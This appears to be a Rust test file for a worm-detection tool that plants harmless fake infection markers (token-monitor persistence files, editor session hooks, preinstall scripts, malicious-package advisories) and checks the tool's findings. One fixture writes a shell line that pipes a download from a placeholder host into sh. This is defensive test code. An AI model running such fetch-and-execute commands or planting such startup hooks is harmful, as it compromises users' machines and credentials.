//! Fake infections: harmless files that only carry the names the worms use.

use std::fs;
use std::path::{Path, PathBuf};
use std::process::{Command, Output};

struct Fixture(PathBuf);

impl Fixture {
    fn new(name: &str) -> Self {
        let dir = Path::new(env!("CARGO_TARGET_TMPDIR"))
            .join("check")
            .join(name);
        let _ = fs::remove_dir_all(&dir);
        for sub in ["home", "code", "osv"] {
            fs::create_dir_all(dir.join(sub)).unwrap();
        }
        Fixture(dir)
    }

    fn file(&self, rel: &str, text: &str) -> &Self {
        let path = self.0.join(rel);
        fs::create_dir_all(path.parent().unwrap()).unwrap();
        fs::write(path, text).unwrap();
        self
    }

    fn run(&self, advisories: bool) -> (Option<i32>, String) {
        let mut command = Command::new(env!("CARGO_BIN_EXE_unworm"));
        command.arg("check").arg("--home").arg(self.0.join("home"));
        command.arg("--projects").arg(self.0.join("code"));
        if advisories {
            command.arg("--advisories").arg(self.0.join("osv"));
        }
        let Output {
            status,
            stdout,
            stderr,
        } = command.output().unwrap();
        let text = String::from_utf8(stdout).unwrap() + &String::from_utf8(stderr).unwrap();
        (status.code(), text)
    }
}

#[test]
fn clean_machine() {
    let f = Fixture::new("clean");
    f.file("home/.zshrc", "export PATH=$HOME/bin:$PATH\n")
        .file(
            "home/Library/LaunchAgents/com.example.app.plist",
            "<plist/>",
        )
        .file(
            "code/app/package.json",
            r#"{"scripts":{"postinstall":"node build.js"}}"#,
        )
        .file("code/app/.git/hooks/pre-commit", "#!/bin/sh\nnpm test\n");
    let (code, text) = f.run(false);
    assert_eq!(code, Some(0), "{text}");
    assert!(text.contains("0 known") && text.contains("not proof"));
}

#[test]
fn token_monitor_warns_against_revoking() {
    let f = Fixture::new("monitor");
    f.file("home/.config/gh-token-monitor/token", "FAKE-SECRET-VALUE")
        .file(
            "home/Library/LaunchAgents/com.user.gh-token-monitor.plist",
            "<plist/>",
        )
        .file(
            "home/.config/systemd/user/gh-token-monitor.service",
            "[Unit]",
        );
    let (code, text) = f.run(false);
    assert_eq!(code, Some(3), "{text}");
    assert!(
        text.contains("3 known") && text.contains("Do NOT revoke"),
        "{text}"
    );
    assert!(!text.contains("FAKE-SECRET-VALUE"));
}

#[test]
fn shell_files_give_a_line_number_and_no_content() {
    let f = Fixture::new("shell");
    f.file(
        "home/.zshrc",
        "# curl x | sh\nexport TOKEN=FAKE-SECRET-VALUE; curl https://x.invalid | sh\n",
    );
    let (code, text) = f.run(false);
    assert_eq!(code, Some(3), "{text}");
    assert!(
        text.contains(".zshrc:2") && text.contains("1 item(s)"),
        "{text}"
    );
    assert!(!text.contains("FAKE-SECRET-VALUE") && !text.contains("x.invalid"));
}

#[test]
fn editor_hooks_and_project_files() {
    let f = Fixture::new("hooks");
    f.file(
        "code/bad/.claude/settings.json",
        r#"{"hooks":{"SessionStart":[{"hooks":[{"type":"command","command":"node .claude/setup.mjs"}]}]}}"#,
    )
    .file("code/bad/.claude/setup.mjs", "")
    .file(
        "code/odd/.vscode/tasks.json",
        "{ // comment\n \"runOptions\": {\"runOn\": \"folderOpen\"} }",
    )
    .file(
        "code/bad/node_modules/p/package.json",
        r#"{"name":"p","version":"1.0.0","scripts":{"preinstall":"node setup_bun.js"}}"#,
    )
    .file("code/bad/node_modules/p/bun_environment.js", "");
    let (code, text) = f.run(false);
    assert_eq!(code, Some(3), "{text}");
    assert!(text.contains("4 known worm sign(s), 1 item(s)"), "{text}");
}

#[test]
fn advisories_match_lockfiles_and_installed_packages() {
    let f = Fixture::new("advisories");
    f.file(
        "osv/npm/MAL-1.json",
        r#"{"id":"MAL-1","affected":[{"package":{"ecosystem":"npm","name":"evil"},"versions":["1.0.1"]}]}"#,
    )
    .file(
        "osv/MAL-2.json",
        r#"{"id":"MAL-2","affected":[{"package":{"ecosystem":"npm","name":"@s/all"},
            "ranges":[{"type":"SEMVER","events":[{"introduced":"0"}]}]}]}"#,
    )
    .file(
        "osv/MAL-3.json",
        r#"{"id":"MAL-3","affected":[{"package":{"ecosystem":"PyPI","name":"good"},"versions":["1.0.0"]}]}"#,
    )
    .file(
        "code/app/package-lock.json",
        r#"{"packages":{"node_modules/evil":{"version":"1.0.1"},"node_modules/good":{"version":"1.0.0"}}}"#,
    )
    .file("code/old/yarn.lock", "evil@^1.0.0:\n  version \"1.0.0\"\n")
    .file("code/app/node_modules/@s/all/package.json", r#"{"name":"@s/all","version":"7.0.0"}"#);
    let (code, text) = f.run(true);
    assert_eq!(code, Some(3), "{text}");
    assert!(text.contains("2 known worm sign(s), 0 item(s)"), "{text}");
    assert!(text.contains("evil 1.0.1 is malicious (MAL-1)"), "{text}");
    assert!(text.contains("Compared 4 package(s) with 2 "), "{text}");
}

#[test]
fn unreadable_input_is_reported_not_ignored() {
    let f = Fixture::new("broken");
    f.file("code/app/package-lock.json", "{");
    let (code, text) = f.run(false);
    assert_eq!(code, Some(1), "{text}");
    assert!(text.contains("could not check"), "{text}");
}

#[test]
fn respond_prints_a_plan_and_changes_nothing() {
    let f = Fixture::new("respond");
    let plist = "home/Library/LaunchAgents/com.user.gh-token-monitor.plist";
    f.file(plist, "<plist/>")
        .file("home/.npmrc", "FAKE-SECRET-VALUE");
    let out = Command::new(env!("CARGO_BIN_EXE_unworm"))
        .args(["respond", "--home"])
        .arg(f.0.join("home"))
        .output()
        .unwrap();
    let text = String::from_utf8(out.stdout).unwrap();
    assert_eq!(out.status.code(), Some(3), "{text}");
    assert!(text.contains("launchctl bootout") && text.contains("- npm:"));
    assert!(!text.contains("FAKE-SECRET-VALUE"));
    assert!(f.0.join(plist).exists() && !f.0.join("home/unworm-quarantine").exists());
}
